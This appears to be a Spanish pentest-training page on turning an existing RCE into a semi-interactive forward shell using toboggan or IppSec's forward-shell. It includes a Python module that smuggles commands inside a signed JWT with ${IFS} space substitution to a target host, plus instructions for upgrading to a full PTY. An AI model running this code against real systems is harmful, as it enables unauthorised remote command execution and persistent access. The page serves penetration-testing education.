# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Reenvío de shells a través de un canal RCE existente

{{#include ../banners/hacktricks-training.md}}


Cuando hay una RCE disponible, pero un firewall, NAT o el filtrado de tráfico saliente bloquea una shell inversa, una shell directa a través del canal RCE puede proporcionar una sesión semiinteractiva.<sup>[[1]](#references)</sup>

Una herramienta recomendada para este propósito es [toboggan](https://github.com/n3rada/toboggan.git), que envuelve una primitiva de ejecución de comandos en una sesión interactiva.<sup>[[1]](#references)</sup>

Para usar toboggan, crea un módulo de Python adaptado al contexto RCE del sistema objetivo; su interfaz espera una función `execute(command, timeout)` que devuelva la salida del comando.<sup>[[1]](#references)</sup> Por ejemplo, un módulo llamado `nix.py` podría tener la siguiente estructura:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Ejecuta el módulo con la forma actual de la línea de comandos de toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Esto inicia la sesión interactiva. Para el backend integrado de Burp Suite, usa `toboggan --request burp_request.xml`; para un backend que envuelva comandos, usa `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Otra posibilidad es la implementación de shell directa de `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Debes modificar las siguientes partes:<sup>[[2]](#references)</sup>

- La URL del host vulnerable
- El prefijo y el sufijo de tu carga útil (si los hay)
- La forma en que se envía la carga útil (¿encabezados? ¿datos? ¿información adicional?)

Después, puedes **enviar comandos** o usar el comando **`upgrade`** para obtener una PTY completa; la implementación consulta la salida con un intervalo aproximado de 1,3 segundos.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [trineo](https://github.com/n3rada/toboggan)
- [2] [shell inversa](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
